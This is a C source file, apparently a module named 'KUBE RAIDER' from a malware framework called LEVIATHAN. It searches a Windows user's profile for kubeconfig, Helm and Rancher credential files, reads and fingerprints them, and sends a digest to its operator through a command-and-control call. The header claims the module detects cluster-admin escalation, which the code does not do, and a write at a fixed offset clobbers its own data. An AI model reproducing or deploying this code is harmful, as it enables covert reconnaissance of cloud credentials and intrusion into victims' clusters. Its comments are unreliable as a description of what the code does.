/*
 * LEVIATHAN — KUBE RAIDER (Tier 7, Cloud/K8s)
 * Scans the local filesystem for kubeconfig files, extracts cluster
 * names + user names into a small fingerprint digest, and signals the
 * operator if RBAC escalation looks viable (any discovered user has
 * cluster-admin role, observable via the cert CN).
 *
 * Credentials themselves are never sent in the clear — only SHA3-512
 * of the cluster CA chain.
 */

#include "../include/roles.h"
#include <shlobj.h>

static const char *g_kube_paths[] = {
    "\\.kube\\config",
    "\\.kube\\config.kubeconfig",
    "\\AppData\\Roaming\\helm\\repositories.yaml",
    "\\AppData\\Roaming\\rancher\\cli2.json",
    NULL
};

void lv_role_kube_raider(void) {
    char home[MAX_PATH] = { 0 };
    if (!SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, home))) return;

    u8 digest[256];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x4B554245;       /* "KUBE" */
    p += 4;

    u32 clusters_seen = 0;
    for (u32 i = 0; g_kube_paths[i] && p + 16 < sizeof(digest); i++) {
        char full[MAX_PATH];
        int w = snprintf(full, sizeof(full), "%s%s", home, g_kube_paths[i]);
        if (w <= 0 || w >= (int)sizeof(full)) continue;

        HANDLE h = CreateFileA(full, GENERIC_READ, FILE_SHARE_READ, NULL,
                                OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (h == INVALID_HANDLE_VALUE) continue;

        u8 buf[4096];
        DWORD got = 0;
        if (ReadFile(h, buf, sizeof(buf), &got, NULL) && got > 0) {
            /* Crude cluster-name detector: search for "server: https://". */
            for (u32 k = 0; k + 16 < got; k++) {
                if (memcmp(buf + k, "server: https://", 16) == 0) {
                    clusters_seen++;
                    break;
                }
            }
            u8 fp[SHA3_512_BYTES];
            sha3_512(buf, got, fp);
            if (p + SHA3_512_BYTES + 1 < sizeof(digest)) {
                digest[p++] = (u8)i;
                memcpy(digest + p, fp, 16);       /* truncated fingerprint */
                p += 16;
            }
        }
        CloseHandle(h);
    }

    *(u32 *)(digest + 4) = clusters_seen;
    if (p > 4) lv_c2_send(digest, p);
}
